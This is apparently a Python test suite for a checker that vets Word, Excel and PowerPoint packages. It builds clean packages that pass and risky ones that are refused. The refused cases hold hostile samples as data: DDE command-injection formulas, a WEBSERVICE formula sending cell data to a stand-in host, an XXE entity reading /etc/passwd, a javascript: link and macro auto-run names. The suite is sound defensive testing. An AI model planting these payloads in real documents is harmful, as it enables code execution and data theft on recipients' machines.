"""E32 S1: the closed check of a whole OOXML package. Good Word, Excel and
PowerPoint packages (and the box's own files) pass and read back; every kind
of content that could act on its own or fetch from elsewhere refuses the
package as a whole, with its stable code. All packages are built here."""
import io
import unittest
import zipfile

import docgen
import ooxml_guard as g
import templates
import templates_test
import xlsx

OOXML = g.OOXML
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 24
GIF = b"GIF89a" + b"\x00" * 20
XML_HEAD = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'


def types(overrides, defaults=()):
    items = [("rels", g.RELS_TYPE), ("xml", "application/xml"), ("png", "image/png")]
    items += list(defaults)
    return XML_HEAD + '<Types xmlns="%s">%s%s</Types>' % (
        g.TYPES_NS, "".join('<Default Extension="%s" ContentType="%s"/>' % d for d in items),
        "".join('<Override PartName="/%s" ContentType="%s"/>' % o for o in overrides))


def rels(*items):
    """(id, kind or full type, target[, external])"""
    out = []
    for item in items:
        rid, kind, target = item[:3]
        external = len(item) > 3 and item[3]
        out.append('<Relationship Id="%s" Type="%s" Target="%s"%s/>' % (
            rid, kind if "/" in kind else g.REL + kind, target,
            ' TargetMode="External"' if external else ""))
    return XML_HEAD + '<Relationships xmlns="%s">%s</Relationships>' % (g.PKG, "".join(out))


def build(parts, order=None):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name in order or parts:
            data = parts[name]
            if data is not None:
                z.writestr(name, data.encode("utf-8") if isinstance(data, str) else data)
    return buf.getvalue()


CORE = ('<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/'
        'core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>T</dc:title>'
        '</cp:coreProperties>')
APP = ('<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/'
       'extended-properties"><Application>Test</Application></Properties>')
THEME = '<a:theme xmlns:a="%s" name="Office"><a:themeElements/></a:theme>' % g.A
ROOT_RELS = (("rId2", "http://schemas.openxmlformats.org/package/2006/relationships/metadata/"
              "core-properties", "docProps/core.xml"),
             ("rId3", "extended-properties", "docProps/app.xml"))
COMMON_TYPES = (("docProps/core.xml", g.CORE_TYPE),
                ("docProps/app.xml", OOXML + "extended-properties+xml"))

# -- Word -------------------------------------------------------------------------------

WP = OOXML + "wordprocessingml."
W_NS = 'xmlns:w="%s" xmlns:r="%s"' % (g.W, g.R)


def word_body(inner=""):
    return ('<w:document %s><w:body><w:p><w:r><w:t>Napi jelentés {{datum}}</w:t></w:r></w:p>'
            '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> TOC \\o '
            '</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
            '<w:p><w:hyperlink r:id="rId5"><w:r><w:t>web</w:t></w:r></w:hyperlink></w:p>'
            '<w:p><w:r><w:drawing><a:blip xmlns:a="%s" r:embed="rId6"/></w:drawing></w:r></w:p>'
            '%s<w:sectPr><w:headerReference w:type="default" r:id="rId4"/></w:sectPr>'
            '</w:body></w:document>') % (W_NS, g.A, inner)


def word_parts(template=False, **over):
    main = WP + ("template" if template else "document") + ".main+xml"
    parts = {
        "[Content_Types].xml": types(COMMON_TYPES + (
            ("word/document.xml", main), ("word/styles.xml", WP + "styles+xml"),
            ("word/settings.xml", WP + "settings+xml"), ("word/header1.xml", WP + "header+xml"),
            ("word/theme/theme1.xml", OOXML + "theme+xml"),
            ("word/fontTable.xml", WP + "fontTable+xml"),
            ("customXml/itemProps1.xml", OOXML + "customXmlProperties+xml"))),
        "_rels/.rels": rels(("rId1", "officeDocument", "word/document.xml"), *ROOT_RELS),
        "docProps/core.xml": CORE, "docProps/app.xml": APP,
        "word/document.xml": word_body(),
        "word/_rels/document.xml.rels": rels(
            ("rId1", "styles", "styles.xml"), ("rId2", "settings", "settings.xml"),
            ("rId3", "theme", "theme/theme1.xml"), ("rId4", "header", "header1.xml"),
            ("rId5", "hyperlink", "https://www.example.hu/", True),
            ("rId6", "image", "media/image1.png"), ("rId7", "fontTable", "fontTable.xml"),
            ("rId8", "customXml", "../customXml/item1.xml")),
        "word/styles.xml": '<w:styles %s/>' % W_NS,
        "word/settings.xml": '<w:settings %s/>' % W_NS,
        "word/fontTable.xml": '<w:fonts %s/>' % W_NS,
        "word/header1.xml": ('<w:hdr %s><w:p><w:fldSimple w:instr=" PAGE "><w:r><w:t>1</w:t>'
                             '</w:r></w:fldSimple></w:p></w:hdr>') % W_NS,
        "word/theme/theme1.xml": THEME,
        "word/media/image1.png": PNG,
        "customXml/item1.xml": '<root><value>x</value></root>',
        "customXml/itemProps1.xml": ('<ds:datastoreItem xmlns:ds="http://schemas.openxmlformats'
                                     '.org/officeDocument/2006/customXml" ds:itemID="{1}"/>'),
        "customXml/_rels/item1.xml.rels": rels(("rId1", "customXmlProps", "itemProps1.xml")),
    }
    parts.update(over)
    return parts


def word(template=False, **over):
    return build(word_parts(template, **over))


def word_with(inner):
    return word(**{"word/document.xml": word_body(inner)})


def word_types(*extra, defaults=()):
    parts = word_parts()
    base = parts["[Content_Types].xml"]
    return base.replace("</Types>", "".join(
        '<Override PartName="/%s" ContentType="%s"/>' % e for e in extra) + "".join(
        '<Default Extension="%s" ContentType="%s"/>' % d for d in defaults) + "</Types>")


def word_doc_rels(*extra):
    return rels(("rId1", "styles", "styles.xml"), ("rId2", "settings", "settings.xml"),
                ("rId3", "theme", "theme/theme1.xml"), ("rId4", "header", "header1.xml"),
                ("rId5", "hyperlink", "https://www.example.hu/", True),
                ("rId6", "image", "media/image1.png"), ("rId7", "fontTable", "fontTable.xml"),
                ("rId8", "customXml", "../customXml/item1.xml"), *extra)


# -- Excel ------------------------------------------------------------------------------

SM = OOXML + "spreadsheetml."
S_NS = 'xmlns="%s" xmlns:r="%s"' % (g.S, g.R)


def sheet(cells="", extra=""):
    return ('<worksheet %s><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c>'
            '<c r="B1"><v>10</v></c></row><row r="2"><c r="B2"><v>5</v></c></row>'
            '<row r="3"><c r="B3"><f>SUM(B1:B2)</f><v>15</v></c>'
            '<c r="C3"><f>\'Heti adatok\'!B2*2</f><v>8</v></c>'
            '<c r="D3"><f>SUM(Table1[Összeg])+Table1[[#Totals],[Összeg]]</f></c>'
            '<c r="E3" t="str"><f>IF(B3&gt;0,"[1]Lap!A1 | x","")</f><v>[1]Lap!A1 | x</v></c>'
            '%s</row></sheetData>'
            '<conditionalFormatting sqref="B1:B2"><cfRule type="expression" priority="1">'
            '<formula>B1&gt;$B$3</formula></cfRule></conditionalFormatting>'
            '<hyperlinks><hyperlink ref="A1" r:id="rId1"/></hyperlinks>%s</worksheet>') % (
        S_NS, cells, extra)


def book_parts(template=False, **over):
    main = SM + ("template" if template else "sheet") + ".main+xml"
    parts = {
        "[Content_Types].xml": types(COMMON_TYPES + (
            ("xl/workbook.xml", main), ("xl/worksheets/sheet1.xml", SM + "worksheet+xml"),
            ("xl/worksheets/sheet2.xml", SM + "worksheet+xml"),
            ("xl/sharedStrings.xml", SM + "sharedStrings+xml"),
            ("xl/styles.xml", SM + "styles+xml"), ("xl/tables/table1.xml", SM + "table+xml"),
            ("xl/calcChain.xml", SM + "calcChain+xml"),
            ("xl/theme/theme1.xml", OOXML + "theme+xml")),
            defaults=(("bin", SM + "printerSettings"),)),
        "_rels/.rels": rels(("rId1", "officeDocument", "xl/workbook.xml"), *ROOT_RELS),
        "docProps/core.xml": CORE, "docProps/app.xml": APP,
        "xl/workbook.xml": ('<workbook %s><sheets><sheet name="Összesítő" sheetId="1" '
                            'r:id="rId1"/><sheet name="Heti adatok" sheetId="2" r:id="rId2"/>'
                            '</sheets><definedNames><definedName name="Bevetel">'
                            "'Heti adatok'!$B$2:$B$9</definedName><definedName "
                            'name="_xlnm.Print_Area" localSheetId="0">Összesítő!$A$1:$E$3'
                            '</definedName></definedNames></workbook>') % S_NS,
        "xl/_rels/workbook.xml.rels": rels(
            ("rId1", "worksheet", "worksheets/sheet1.xml"),
            ("rId2", "worksheet", "/xl/worksheets/sheet2.xml"),
            ("rId3", "sharedStrings", "sharedStrings.xml"), ("rId4", "styles", "styles.xml"),
            ("rId5", "theme", "theme/theme1.xml"), ("rId6", "calcChain", "calcChain.xml")),
        "xl/worksheets/sheet1.xml": sheet(),
        "xl/worksheets/_rels/sheet1.xml.rels": rels(
            ("rId1", "hyperlink", "mailto:penzugy@example.hu", True),
            ("rId2", "table", "../tables/table1.xml"),
            ("rId3", "printerSettings", "../printerSettings/printerSettings1.bin")),
        "xl/worksheets/sheet2.xml": '<worksheet %s><sheetData/></worksheet>' % S_NS,
        "xl/sharedStrings.xml": '<sst %s><si><t>Bevétel</t></si></sst>' % S_NS,
        "xl/styles.xml": '<styleSheet %s/>' % S_NS,
        "xl/calcChain.xml": '<calcChain %s><c r="B3" i="1"/></calcChain>' % S_NS,
        "xl/theme/theme1.xml": THEME,
        "xl/tables/table1.xml": ('<table %s id="1" name="Table1" ref="A1:B2"><tableColumns '
                                 'count="2"><tableColumn id="1" name="Tétel"/><tableColumn id="2" '
                                 'name="Összeg"/></tableColumns></table>') % S_NS,
        "xl/printerSettings/printerSettings1.bin": b"\x00\x01DEVMODE",
    }
    parts.update(over)
    return parts


def book(template=False, **over):
    return build(book_parts(template, **over))


def book_types(*extra):
    return book_parts()["[Content_Types].xml"].replace("</Types>", "".join(
        '<Override PartName="/%s" ContentType="%s"/>' % e for e in extra) + "</Types>")


def book_rels(*extra):
    return rels(("rId1", "worksheet", "worksheets/sheet1.xml"),
                ("rId2", "worksheet", "/xl/worksheets/sheet2.xml"),
                ("rId3", "sharedStrings", "sharedStrings.xml"), ("rId4", "styles", "styles.xml"),
                ("rId5", "theme", "theme/theme1.xml"), ("rId6", "calcChain", "calcChain.xml"),
                *extra)


def with_formula(formula):
    return book(**{"xl/worksheets/sheet1.xml": sheet(
        '<c r="F3"><f>%s</f></c>' % formula.replace("&", "&amp;").replace("<", "&lt;"))})


# -- PowerPoint -------------------------------------------------------------------------

PM = OOXML + "presentationml."
P_NS = 'xmlns:p="%s" xmlns:a="%s" xmlns:r="%s"' % (g.P, g.A, g.R)


def slide(inner=""):
    return ('<p:sld %s><p:cSld><p:spTree><p:sp><p:nvSpPr><p:cNvPr id="2" name="Cím">'
            '<a:hlinkClick r:id="" action="ppaction://hlinkshowjump?jump=nextslide"/></p:cNvPr>'
            '</p:nvSpPr><p:txBody><a:p><a:r><a:t>Értékesítés</a:t></a:r></a:p></p:txBody>'
            '</p:sp><p:pic><p:blipFill><a:blip r:embed="rId2"/></p:blipFill></p:pic>%s'
            '</p:spTree></p:cSld></p:sld>') % (P_NS, inner)


def deck_parts(template=False, **over):
    main = PM + ("template" if template else "presentation") + ".main+xml"
    parts = {
        "[Content_Types].xml": types(COMMON_TYPES + (
            ("ppt/presentation.xml", main),
            ("ppt/slideMasters/slideMaster1.xml", PM + "slideMaster+xml"),
            ("ppt/slideLayouts/slideLayout1.xml", PM + "slideLayout+xml"),
            ("ppt/slides/slide1.xml", PM + "slide+xml"),
            ("ppt/slides/slide2.xml", PM + "slide+xml"),
            ("ppt/theme/theme1.xml", OOXML + "theme+xml"),
            ("ppt/presProps.xml", PM + "presProps+xml")),
            defaults=(("gif", "image/gif"),)),
        "_rels/.rels": rels(("rId1", "officeDocument", "ppt/presentation.xml"), *ROOT_RELS),
        "docProps/core.xml": CORE, "docProps/app.xml": APP,
        "ppt/presentation.xml": ('<p:presentation %s><p:sldMasterIdLst><p:sldMasterId '
                                 'id="2147483648" r:id="rId1"/></p:sldMasterIdLst><p:sldIdLst>'
                                 '<p:sldId id="257" r:id="rId3"/><p:sldId id="256" r:id="rId2"/>'
                                 '</p:sldIdLst></p:presentation>') % P_NS,
        "ppt/_rels/presentation.xml.rels": rels(
            ("rId1", "slideMaster", "slideMasters/slideMaster1.xml"),
            ("rId2", "slide", "slides/slide1.xml"), ("rId3", "slide", "slides/slide2.xml"),
            ("rId4", "theme", "theme/theme1.xml"), ("rId5", "presProps", "presProps.xml")),
        "ppt/presProps.xml": '<p:presentationPr %s/>' % P_NS,
        "ppt/slideMasters/slideMaster1.xml": ('<p:sldMaster %s><p:cSld><p:spTree/></p:cSld>'
                                              '<p:sldLayoutIdLst><p:sldLayoutId id="2147483649" '
                                              'r:id="rId1"/></p:sldLayoutIdLst></p:sldMaster>'
                                              % P_NS),
        "ppt/slideMasters/_rels/slideMaster1.xml.rels": rels(
            ("rId1", "slideLayout", "../slideLayouts/slideLayout1.xml"),
            ("rId2", "theme", "../theme/theme1.xml"), ("rId3", "image", "../media/logo.gif")),
        "ppt/slideLayouts/slideLayout1.xml": ('<p:sldLayout %s type="title"><p:cSld><p:spTree/>'
                                              '</p:cSld></p:sldLayout>' % P_NS),
        "ppt/slideLayouts/_rels/slideLayout1.xml.rels": rels(
            ("rId1", "slideMaster", "../slideMasters/slideMaster1.xml")),
        "ppt/slides/slide1.xml": slide(),
        "ppt/slides/_rels/slide1.xml.rels": rels(
            ("rId1", "slideLayout", "../slideLayouts/slideLayout1.xml"),
            ("rId2", "image", "../media/image1.png"),
            ("rId3", "hyperlink", "https://www.example.hu/termek", True)),
        "ppt/slides/slide2.xml": slide(),
        "ppt/slides/_rels/slide2.xml.rels": rels(
            ("rId1", "slideLayout", "../slideLayouts/slideLayout1.xml"),
            ("rId2", "image", "../media/image1.png")),
        "ppt/theme/theme1.xml": THEME,
        "ppt/media/image1.png": PNG, "ppt/media/logo.gif": GIF,
    }
    parts.update(over)
    return parts


def deck(template=False, **over):
    return build(deck_parts(template, **over))


def deck_types(*extra, defaults=()):
    return deck_parts()["[Content_Types].xml"].replace("</Types>", "".join(
        '<Override PartName="/%s" ContentType="%s"/>' % e for e in extra) + "".join(
        '<Default Extension="%s" ContentType="%s"/>' % d for d in defaults) + "</Types>")


def slide_rels(*extra):
    return rels(("rId1", "slideLayout", "../slideLayouts/slideLayout1.xml"),
                ("rId2", "image", "../media/image1.png"),
                ("rId3", "hyperlink", "https://www.example.hu/termek", True), *extra)


SLIDE_RELS = "ppt/slides/_rels/slide1.xml.rels"
DOC_RELS = "word/_rels/document.xml.rels"
SHEET_RELS = "xl/worksheets/_rels/sheet1.xml.rels"


class GoodPackagesTest(unittest.TestCase):
    def test_word_reads_back(self):
        pkg = g.check(word(), "docx", name="C:\\minta\\Napi jelentés.docx")
        self.assertEqual((pkg.format, pkg.template, pkg.main), ("docx", False, "word/document.xml"))
        self.assertEqual(pkg.related(pkg.main, "header"), ["word/header1.xml"])
        self.assertEqual(pkg.related(pkg.main, "customXml"), ["customXml/item1.xml"])
        link = pkg.rel(pkg.main, "rId5")
        self.assertEqual((link.kind, link.target, link.external),
                         ("hyperlink", "https://www.example.hu/", True))
        self.assertEqual(pkg.content_type("WORD/media/image1.png"), "image/png")
        self.assertIn("{{datum}}", pkg.xml(pkg.main).find(".//{%s}t" % g.W).text)
        self.assertEqual(pkg.summary()["pictures"], 1)
        # Without an expected kind the package says what it is.
        self.assertEqual(g.check(word()).format, "docx")

    def test_workbook_reads_back_with_its_formulas(self):
        pkg = g.check(book(), "xlsx")
        self.assertEqual(pkg.sheets(), [("Összesítő", "xl/worksheets/sheet1.xml"),
                                        ("Heti adatok", "xl/worksheets/sheet2.xml")])
        self.assertEqual(pkg.related("xl/worksheets/sheet1.xml", "table"),
                         ["xl/tables/table1.xml"])
        formulas = [f.text for f in pkg.xml("xl/worksheets/sheet1.xml").iter("{%s}f" % g.S)]
        self.assertEqual(formulas[0], "SUM(B1:B2)")
        self.assertEqual(len(formulas), 4)

    def test_presentation_reads_back_in_show_order(self):
        pkg = g.check(deck(), "pptx")
        self.assertEqual(pkg.slides(), ["ppt/slides/slide2.xml", "ppt/slides/slide1.xml"])
        self.assertEqual(pkg.masters(), ["ppt/slideMasters/slideMaster1.xml"])
        self.assertEqual(pkg.related(pkg.masters()[0], "image"), ["ppt/media/logo.gif"])

    def test_templates_are_marked_and_become_documents(self):
        for blob, fmt, name in ((word(True), "docx", "a.dotx"), (book(True), "xlsx", "a.xltx"),
                                (deck(True), "pptx", "a.potx")):
            pkg = g.check(blob, fmt, name=name)
            self.assertTrue(pkg.template)
            again = g.check(pkg.rebuild(document=True), fmt)
            self.assertFalse(again.template)
            self.assertEqual(again.content_type(again.main), g.DOCUMENT_MAIN[fmt])

    def test_the_box_own_files_pass(self):
        frame = templates.read_docx_frame(templates_test.word_file())
        for blob, fmt in (
                (docgen.render_docx("# Cím\n\n- egy\n- kettő\n\n| a | b |\n|---|---|\n| 1 | 2 |",
                                    "T"), "docx"),
                (docgen.render_docx("# Cím\n\nszöveg", "T", frame), "docx"),
                (docgen.render_pptx("# Deck\n\n## Egy\n- pont\nChart: A=1, B=2\n\n## Kettő\n"
                                    "- pont", "T"), "pptx"),
                (xlsx.workbook([{"name": "Lap", "rows": [["a", 1], ["b", 2]]}]), "xlsx")):
            self.assertEqual(g.check(blob, fmt).format, fmt)

    def test_rebuild_changes_parts_and_checks_the_result(self):
        pkg = g.check(word(), "docx")
        out = g.check(pkg.rebuild({"word/document.xml": word_body().replace("{{datum}}",
                                                                           "2026-12-04")}))
        self.assertNotIn(b"{{datum}}", out.data("word/document.xml"))
        self.assertEqual(out.data("word/media/image1.png"), PNG)
        # The filler's output passes the same check: a field that fetches does not.
        with self.assertRaises(g.OoxmlInvalid) as caught:
            pkg.rebuild({"word/document.xml": word_body(
                '<w:p><w:fldSimple w:instr="INCLUDETEXT c:\\\\x.docx"/></w:p>')})
        self.assertEqual(caught.exception.code, "unsafe_field")
        with self.assertRaises(g.OoxmlInvalid) as caught:
            pkg.rebuild({"word/media/image1.png": None})
        self.assertEqual(caught.exception.code, "broken")

    def test_formulas_that_stay_inside(self):
        for formula in ("SUM(B1:B2)", "'Heti adatok'!B2", "Table1[Összeg]",
                        "SUM(Table1[[#This Row],[Összeg]])", "[@Összeg]*2",
                        'IF(A1="[1]x!|y",1,0)', "'It''s'!A1", "_xlfn.XLOOKUP(A1,B:B,C:C)",
                        "HYPERLINK(\"https://x\",\"x\")", "ROUND(AVERAGE(B1:B9),2)", ""):
            g.check_formula(formula, "t")


class RefusedPackagesTest(unittest.TestCase):
    def refused(self, code, blob, kind=None, name=None, limits=g.LIMITS):
        with self.assertRaises(g.OoxmlInvalid, msg=code) as caught:
            g.check(blob, kind, name=name, limits=limits)
        self.assertEqual(caught.exception.code, code, caught.exception)
        self.assertIn(caught.exception.code, g.CODES)

    def test_wrong_kind_or_not_a_package(self):
        self.refused("not_xlsx", word(), "xlsx")
        self.refused("not_pptx", book(), "pptx")
        self.refused("not_docx", b"PK\x03\x04 nope", "docx")
        self.refused("not_ooxml", b"hello")
        self.refused("not_docx", word(), "docx", name="a.pdf")
        self.refused("not_ooxml", word(), name="a.pdf")
        self.refused("not_xlsx", word(), name="a.docx", kind="xlsx")
        self.refused("not_docx", word(**{"[Content_Types].xml": None}), "docx")
        self.refused("not_docx", word(**{"_rels/.rels": rels()}), "docx")

    def test_macros(self):
        vba = "application/vnd.ms-office.vbaProject"
        for blob, name in (
                (word(), "Napi.docm"), (book(), "Heti.xlsm"), (deck(), "Deck.pptm"),
                (word(**{"word/vbaProject.bin": b"x"}), None),
                (book(**{"xl/vbaProject.bin": b"x"}), None),
                (word(**{"[Content_Types].xml": word_types().replace(
                    WP + "document.main+xml",
                    "application/vnd.ms-word.document.macroEnabled.main+xml")}), None),
                (deck(**{"[Content_Types].xml": deck_types(("ppt/x.bin", vba)),
                         "ppt/x.bin": b"x"}), None),
                # ActiveX and form controls.
                (word(**{"word/activeX/activeX1.xml": "<ax/>"}), None),
                (word_with('<w:p><w:r><w:control r:id="rId9"/></w:r></w:p>'), None),
                (deck(**{"ppt/slides/slide1.xml": slide(
                    '<p:controls><p:control name="x" r:id="rId9"/></p:controls>')}), None),
                (book(**{"xl/worksheets/sheet1.xml": sheet(extra='<controls/>')}), None),
                # An Excel 4 macro sheet and its auto-run name.
                (book(**{"[Content_Types].xml": book_types(
                    ("xl/macrosheets/sheet1.xml", "application/vnd.ms-excel.macrosheet+xml")),
                         "xl/macrosheets/sheet1.xml": "<xm:macrosheet xmlns:xm='x'/>"}), None),
                (book(**{"xl/workbook.xml": book_parts()["xl/workbook.xml"].replace(
                    'name="Bevetel"', 'name="Auto_Open"')}), None),
                # Ribbon customisation calls macros back.
                (word(**{"_rels/.rels": rels(
                    ("rId1", "officeDocument", "word/document.xml"), *ROOT_RELS,
                    ("rId9", "http://schemas.microsoft.com/office/2007/relationships/ui/"
                     "extensibility", "customUI/customUI14.xml")),
                    "customUI/customUI14.xml": "<customUI/>"}), None),
                # PowerPoint actions that run a program or a macro.
                (deck(**{"ppt/slides/slide1.xml": slide().replace(
                    "ppaction://hlinkshowjump?jump=nextslide", "ppaction://program")}), None),
                (deck(**{"ppt/slides/slide1.xml": slide().replace(
                    "ppaction://hlinkshowjump?jump=nextslide", "ppaction://macro?name=x")}),
                 None)):
            self.refused("macros", blob, name=name)

    def test_embedded_objects(self):
        ole = OOXML + "oleObject"
        for blob in (
                word(**{"[Content_Types].xml": word_types(("word/embeddings/oleObject1.bin",
                                                           ole)),
                        "word/embeddings/oleObject1.bin": b"\xd0\xcf\x11\xe0"}),
                book(**{"[Content_Types].xml": book_types(
                    ("xl/embeddings/Microsoft_Word_Document.docx", WP[:-1])),
                    "xl/embeddings/Microsoft_Word_Document.docx": b"PK"}),
                word(**{DOC_RELS: word_doc_rels(("rId9", "oleObject", "embeddings/o.bin"))}),
                word(**{DOC_RELS: word_doc_rels(("rId9", "package", "embeddings/a.xlsx"))}),
                word(**{DOC_RELS: word_doc_rels(("rId9", "aFChunk", "afchunk.htm"))}),
                word_with('<w:p><w:r><w:object><o:OLEObject xmlns:o="urn:schemas-microsoft-com:'
                          'office:office" ProgID="Excel.Sheet.12"/></w:object></w:r></w:p>'),
                word_with('<w:altChunk r:id="rId9"/>'),
                book(**{"xl/worksheets/sheet1.xml": sheet(extra='<oleObjects/>')}),
                deck(**{"ppt/slides/slide1.xml": slide(
                    '<p:graphicFrame><a:graphic><a:graphicData><p:oleObj r:id="rId9"/>'
                    '</a:graphicData></a:graphic></p:graphicFrame>')})):
            self.refused("embedded_object", blob)

    def test_linked_content(self):
        for blob in (
                # Anything external but an http/https/mailto hyperlink.
                word(**{DOC_RELS: word_doc_rels(("rId9", "image", "http://x/logo.png", True))}),
                word(**{DOC_RELS: word_doc_rels(("rId9", "hyperlink", "file:///c:/x.docx",
                                                 True))}),
                word(**{DOC_RELS: word_doc_rels(("rId9", "hyperlink", "\\\\srv\\share\\x",
                                                 True))}),
                book(**{SHEET_RELS: rels(("rId1", "hyperlink", "javascript:alert(1)", True),
                                         ("rId2", "table", "../tables/table1.xml"))}),
                deck(**{SLIDE_RELS: slide_rels(("rId9", "image", "https://x/a.png", True))}),
                # Subdocuments.
                word(**{DOC_RELS: word_doc_rels(("rId9", "subDocument", "c:/x.docx", True))}),
                # Pulled in by an attribute, with no relationship to show it.
                word_with('<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml">'
                          '<v:imagedata src="\\\\srv\\x.png"/></v:shape></w:pict></w:r></w:p>'),
                deck(**{"ppt/slides/slide1.xml": slide().replace(
                    "ppaction://hlinkshowjump?jump=nextslide", "ppaction://hlinkfile")}),
                deck(**{"[Content_Types].xml": deck_types(defaults=(("svg", "image/svg+xml"),)),
                        SLIDE_RELS: slide_rels(("rId9", "image", "../media/a.svg")),
                        "ppt/media/a.svg": '<svg xmlns="http://www.w3.org/2000/svg"><image '
                                           'href="https://x/a.png"/></svg>'})):
            self.refused("linked_content", blob)

    def test_external_data(self):
        link = SM + "externalLink+xml"
        for blob in (
                book(**{"[Content_Types].xml": book_types(("xl/externalLinks/externalLink1.xml",
                                                           link)),
                        "xl/externalLinks/externalLink1.xml": "<externalLink/>"}),
                book(**{"xl/_rels/workbook.xml.rels": book_rels(
                    ("rId9", "externalLink", "externalLinks/externalLink1.xml"))}),
                book(**{"[Content_Types].xml": book_types(("xl/connections.xml",
                                                           SM + "connections+xml")),
                        "xl/connections.xml": "<connections/>"}),
                book(**{SHEET_RELS: rels(("rId1", "hyperlink", "mailto:a@example.hu", True),
                                         ("rId2", "queryTable", "../queryTables/q1.xml"))}),
                book(**{"xl/workbook.xml": book_parts()["xl/workbook.xml"].replace(
                    "</workbook>", '<externalReferences><externalReference r:id="rId9"/>'
                    '</externalReferences></workbook>')}),
                with_formula("[1]Lap1!A1*2"), with_formula("SUM('[1]Heti lap'!B2:B9)"),
                with_formula("[1]!Bevetel"), with_formula("'C:\\penzugy\\[w47.xlsx]Lap'!A1"),
                with_formula("[w47.xlsx]Lap!A1"),
                book(**{"xl/workbook.xml": book_parts()["xl/workbook.xml"].replace(
                    "'Heti adatok'!$B$2:$B$9", "[2]Heti!$B$2:$B$9")}),
                word(**{"word/settings.xml": '<w:settings %s><w:mailMerge><w:connectString '
                                             'w:val="DSN=x"/></w:mailMerge></w:settings>'
                                             % W_NS})):
            self.refused("external_data", blob)

    def test_unsafe_formulas(self):
        for formula in ("cmd|' /C calc'!A0", "=MSEXCEL|'\\..\\..\\calc'!''",
                        "_xlfn.WEBSERVICE(\"https://x/?\"&A1)", "WEBSERVICE(A1)",
                        "_xlfn.IMAGE(\"https://x/a.png\")", "RTD(\"x.server\",,\"a\")",
                        "CALL(\"kernel32\",\"x\",\"J\")", "REGISTER.ID(\"x\",\"y\")",
                        "_xludf.MyMacro(A1)", "_xll.AddinFn(1)", "exec(\"calc\")"):
            self.refused("unsafe_formula", with_formula(formula))
        # Conditional formats and chart series are formulas too.
        self.refused("unsafe_formula", book(**{"xl/worksheets/sheet1.xml": sheet().replace(
            "B1&gt;$B$3", "WEBSERVICE(A1)")}))

    def test_word_fields(self):
        for instr in ("INCLUDETEXT \"c:\\\\x.docx\"", "INCLUDEPICTURE \"http://x/a.png\"",
                      "DDEAUTO c:\\\\windows\\\\cmd.exe", "DDE x y", "LINK Excel.Sheet x",
                      "DATABASE \\d x", "MACROBUTTON x y", "IMPORT x"):
            self.refused("unsafe_field", word_with(
                '<w:p><w:fldSimple w:instr="%s"/></w:p>' % instr.replace('"', "&quot;")))
        # Spread over runs, as Word writes it.
        self.refused("unsafe_field", word_with(
            '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD'
            '</w:instrText></w:r><w:r><w:instrText>EAUTO x</w:instrText></w:r><w:r><w:fldChar '
            'w:fldCharType="end"/></w:r></w:p>'))
        self.refused("unsafe_field", word(**{"word/header1.xml": word_parts()[
            "word/header1.xml"].replace(" PAGE ", "INCLUDETEXT x")}))

    def test_pivots_revisions_comments(self):
        cases = {
            "pivot": [
                book(**{"[Content_Types].xml": book_types(
                    ("xl/pivotCache/pivotCacheDefinition1.xml",
                     SM + "pivotCacheDefinition+xml")),
                    "xl/pivotCache/pivotCacheDefinition1.xml": "<pivotCacheDefinition/>"}),
                book(**{SHEET_RELS: rels(("rId1", "hyperlink", "mailto:a@example.hu", True),
                                         ("rId2", "pivotTable", "../pivotTables/p1.xml"))})],
            "revisions": [
                word_with('<w:p><w:ins w:id="1" w:author="A"><w:r><w:t>új</w:t></w:r></w:ins>'
                          '</w:p>'),
                word_with('<w:p><w:del w:id="1" w:author="A"><w:r><w:delText>régi</w:delText>'
                          '</w:r></w:del></w:p>'),
                word_with('<w:p><w:r><w:rPr><w:b/><w:rPrChange w:id="2" w:author="A"><w:rPr/>'
                          '</w:rPrChange></w:rPr><w:t>x</w:t></w:r></w:p>'),
                book(**{"[Content_Types].xml": book_types(
                    ("xl/revisions/revisionHeaders.xml", SM + "revisionHeaders+xml")),
                    "xl/revisions/revisionHeaders.xml": "<headers/>"})],
            "comments": [
                word_with('<w:p><w:commentRangeStart w:id="0"/><w:r><w:t>x</w:t></w:r>'
                          '<w:commentRangeEnd w:id="0"/></w:p>'),
                word(**{"[Content_Types].xml": word_types(("word/comments.xml",
                                                           WP + "comments+xml")),
                        "word/comments.xml": "<w:comments %s/>" % W_NS}),
                book(**{"[Content_Types].xml": book_types(("xl/comments1.xml",
                                                           SM + "comments+xml")),
                        "xl/comments1.xml": "<comments/>"}),
                book(**{SHEET_RELS: rels(("rId1", "hyperlink", "mailto:a@example.hu", True),
                                         ("rId2", "comments", "../comments1.xml"))}),
                deck(**{"[Content_Types].xml": deck_types(
                    ("ppt/comments/modernComment_1.xml",
                     "application/vnd.ms-powerpoint.comments+xml")),
                    "ppt/comments/modernComment_1.xml": "<p188:cmLst xmlns:p188='x'/>"})],
        }
        for code, blobs in cases.items():
            for blob in blobs:
                self.refused(code, blob)

    def test_dtd_unknown_parts_and_pictures(self):
        self.refused("unsupported_content", word(**{
            "word/styles.xml": '<!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]>'
                               '<w:styles %s/>' % W_NS}))
        self.refused("unsupported_content", book(**{
            "xl/sharedStrings.xml": '<!DOCTYPE sst [<!ENTITY l "lol"><!ENTITY l2 "&l;&l;">]>'
                                    '<sst %s/>' % S_NS}))
        # A part type outside the whitelist, and an XML part with no type of its own.
        self.refused("unsupported_content", deck(**{
            "[Content_Types].xml": deck_types(defaults=(("mp4", "video/mp4"),)),
            "ppt/media/v.mp4": b"\x00\x00\x00\x18ftypmp42"}))
        self.refused("unsupported_content", word(**{"word/extra.xml": "<x/>"}))
        self.refused("unsupported_content", book(**{"xl/x.exe": b"MZ"}))
        self.refused("picture_type", deck(**{"ppt/media/image1.png": GIF}))
        self.refused("picture_type", word(**{
            "[Content_Types].xml": word_types(defaults=(("wdp", "image/vnd.ms-photo"),)),
            "word/media/a.wdp": b"II\xbc\x01"}))

